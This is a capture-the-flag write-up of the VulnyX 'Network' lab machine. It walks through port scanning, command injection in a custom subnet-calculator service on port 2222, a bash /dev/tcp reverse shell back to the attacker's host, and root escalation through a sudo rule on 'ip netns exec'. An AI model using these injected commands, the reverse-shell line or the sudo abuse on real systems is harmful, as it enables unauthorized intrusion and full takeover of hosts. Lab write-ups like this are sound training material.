---
title: "VulnyX: Network"
date: 2026-12-02
draft: false
summary: "A VulnyX writeup covering enumeration of a custom TCP service, exploitation of an unauthenticated command injection vulnerability, and privilege escalation via a sudo misconfiguration on the ip binary."
ShowToc: true
TocOpen: false
cover:
  image: "image.png"
  alt: "VulnyX Network machine"
  relative: true
---

## Machine Information

| Field       | Value                                   |
|-------------|------------------------------------------|
| Platform    | [VulnyX](https://vulnyx.com/)            |
| Machine     | Network                                  |
| OS          | Linux (Debian)                           |
| IP Address  | 192.168.100.156                          |
| Difficulty  | Easy                                     |

## Summary

Network exposes a custom service on TCP port 2222 that accepts an IPv4 address and returns subnet calculations. The input is passed to a shell without sanitization, allowing OS command injection and an initial foothold as the user `net`. Privilege escalation to root is achieved through a sudo rule that permits the `ip` binary to run as root without a password, which can be abused via its `netns exec` feature to spawn a root shell.

![VulnyX machine page](image.png)

## Enumeration

### Network Scan

The target's IP address was identified with `arp-scan`, and imported into VirtualBox as an OVA on a bridged network adapter alongside the attacking host.

![VirtualBox import](image-1.png)
![Assigned IP address](image-2.png)

### Port Scan

An `nmap` scan was run against the host with default scripts and service/version detection:

```text
# Nmap 7.991 scan initiated Thu Dec 10 08:09:48 2026 as: /usr/lib/nmap/nmap --privileged -sCV -oN vulnxy.scan 192.168.100.156
Nmap scan report for 192.168.100.156
Host is up (0.00041s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http          Apache httpd 2.4.67 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.67 (Debian)
2222/tcp open  EtherNetIP-1?
| fingerprint-strings:
|   GenericLines:
|     Enter an IPv4 address to retrieve network information (e.g. 10.10.10.10):
|     Retrieving network information for:
|     INVALID ADDRESS:
|     Network information retrieved successfully.
|   NULL:
|_    Enter an IPv4 address to retrieve network information (e.g. 10.10.10.10):
8080/tcp open  http          Apache httpd 2.4.67 ((Debian))
|_http-server-header: Apache/2.4.67 (Debian)
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Apache2 Debian Default Page: It works
MAC Address: 08:00:27:B7:DA:95 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec 10 08:11:19 2026 -- 1 IP address (1 host up) scanned in 91.73 seconds
```

**Open ports:**

| Port | Service      | Notes                                 |
|------|--------------|----------------------------------------|
| 22   | ssh          | OpenSSH 8.4p1                          |
| 80   | http         | Apache default page                    |
| 2222 | unrecognized | Custom network-info service            |
| 8080 | http         | Apache default page                    |

### Web Enumeration

Ports 80 and 8080 both served the Apache default page. Directory brute-forcing with `gobuster` and `ffuf` returned no additional content of interest.

![Apache default page on port 80/8080](image-3.png)

```text
$ gobuster dir -w common.txt -u http://192.168.100.156
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.100.156
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 320]
.htpasswd            (Status: 403) [Size: 320]
.htaccess            (Status: 403) [Size: 320]
index.html           (Status: 200) [Size: 10701]
server-status        (Status: 403) [Size: 320]
Progress: 4686 / 4686 (100.00%)
===============================================================
Finished
===============================================================
```

```text
$ ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt:FUZZ -u http://192.168.100.156:FUZZ
:: Method           : GET
:: URL              : http://192.168.100.156:FUZZ
:: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
:: Progress: [4752/4752] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 4752 ::
```

### Service on Port 2222

Port 2222 served a plaintext prompt that accepts an IPv4 address and returns subnet information. This was first explored through a browser, then interacted with directly over `netcat`.

![Web on port 2222](image-4.png)

```text
$ nc 192.168.100.156 2222

[i] Enter an IPv4 address to retrieve network information (e.g. 10.10.10.10): 127.0.0.1
[*] Retrieving network information for: 127.0.0.1...
───────────────────────────────────────────────────────────────────────────────────────────
Address:   127.0.0.1            01111111.00000000.00000000. 00000001
Netmask:   255.255.255.0 = 24   11111111.11111111.11111111. 00000000
Wildcard:  0.0.0.255            00000000.00000000.00000000. 11111111
=>
Network:   127.0.0.0/24         01111111.00000000.00000000. 00000000
HostMin:   127.0.0.1            01111111.00000000.00000000. 00000001
HostMax:   127.0.0.254          01111111.00000000.00000000. 11111110
Broadcast: 127.0.0.255          01111111.00000000.00000000. 11111111
Hosts/Net: 254                   Class A, Loopback

───────────────────────────────────────────────────────────────────────────────────────────
[+] Network information retrieved successfully.
```

## Exploitation

The service's output suggested the input was passed directly to a shell command without sanitization. Appending a shell metacharacter after the IP address confirmed OS command injection:

```text
$ nc 192.168.100.156 2222

[i] Enter an IPv4 address to retrieve network information (e.g. 10.10.10.10): 127.0.0.1 ;ls
[*] Retrieving network information for: 127.0.0.1 ;ls...
───────────────────────────────────────────────────────────────────────────────────────────
Address:   127.0.0.1            01111111.00000000.00000000. 00000001
Netmask:   255.255.255.0 = 24   11111111.11111111.11111111. 00000000
Wildcard:  0.0.0.255            00000000.00000000.00000000. 11111111
=>
Network:   127.0.0.0/24         01111111.00000000.00000000. 00000000
HostMin:   127.0.0.1            01111111.00000000.00000000. 00000001
HostMax:   127.0.0.254          01111111.00000000.00000000. 11111110
Broadcast: 127.0.0.255          01111111.00000000.00000000. 11111111
Hosts/Net: 254                   Class A, Loopback

user.txt
───────────────────────────────────────────────────────────────────────────────────────────
[+] Network information retrieved successfully.
```

The injected `ls` command executed and revealed a `user.txt` file in the current working directory, confirming command execution as the service's running user.

### Gaining a Reverse Shell

A bash one-liner reverse shell, generated with [revshells.com](http://revshells.com), was chained onto the injection to obtain an interactive connection back to the attacking host:

```text
sh -i >& /dev/tcp/192.168.100.101/4444 0>&1
```

A listener was started locally, and the payload was submitted through the vulnerable service:

```text
$ nc 192.168.100.156 2222

[i] Enter an IPv4 address to retrieve network information (e.g. 10.10.10.10): 1.1.1.1; sh -i >& /dev/tcp/192.168.100.101/4444 0>&1
[*] Retrieving network information for: 1.1.1.1; sh -i >& /dev/tcp/192.168.100.101/4444 0>&1...
```

```text
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.100.101] from (UNKNOWN) [192.168.100.156] 49818
sh: 0: can't access tty; job control turned off
$ whoami
net
$
```

The shell was then upgraded to a fully interactive TTY:

```text
script /dev/null -c bash
```

Press `Ctrl + Z`, then:

```text
stty raw -echo; fg
reset xterm
export TERM=xterm
export BASH=bash
```

```text
net@network:~$
```

The user flag was retrieved from the home directory:

**User flag:** `ed57ab104e04339fcc95e35865eb1e79`

## Privilege Escalation

Sudo permissions for the current user were enumerated:

```text
sudo -l
Matching Defaults entries for net on network:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User net may run the following commands on network:
    (root) NOPASSWD: /usr/bin/ip
```

The `net` user can run `/usr/bin/ip` as root without a password. Checking [GTFOBins](https://gtfobins.org/) confirmed that `ip` can be abused through its `netns exec` subcommand to execute an arbitrary shell inside a new network namespace, running as root:

![GTFOBins entry for ip](image-5.png)

```text
net@network:~$ sudo ip netns add bar
net@network:~$ sudo ip netns exec bar /bin/sh -p
# id; whoami
uid=0(root) gid=0(root) groups=0(root)
root
# ls
root.txt
```

**Root flag:** `6881d504c6a19cd5d15dddfc9745e026`

## Conclusion

Network demonstrates two common real-world weaknesses: untrusted input passed directly to a shell (OS command injection), and an overly permissive sudo rule granting NOPASSWD access to a binary with known privilege escalation primitives (`ip netns exec`). Input validation on the custom service and a review of sudo rules against GTFOBins would have prevented both stages of this chain.
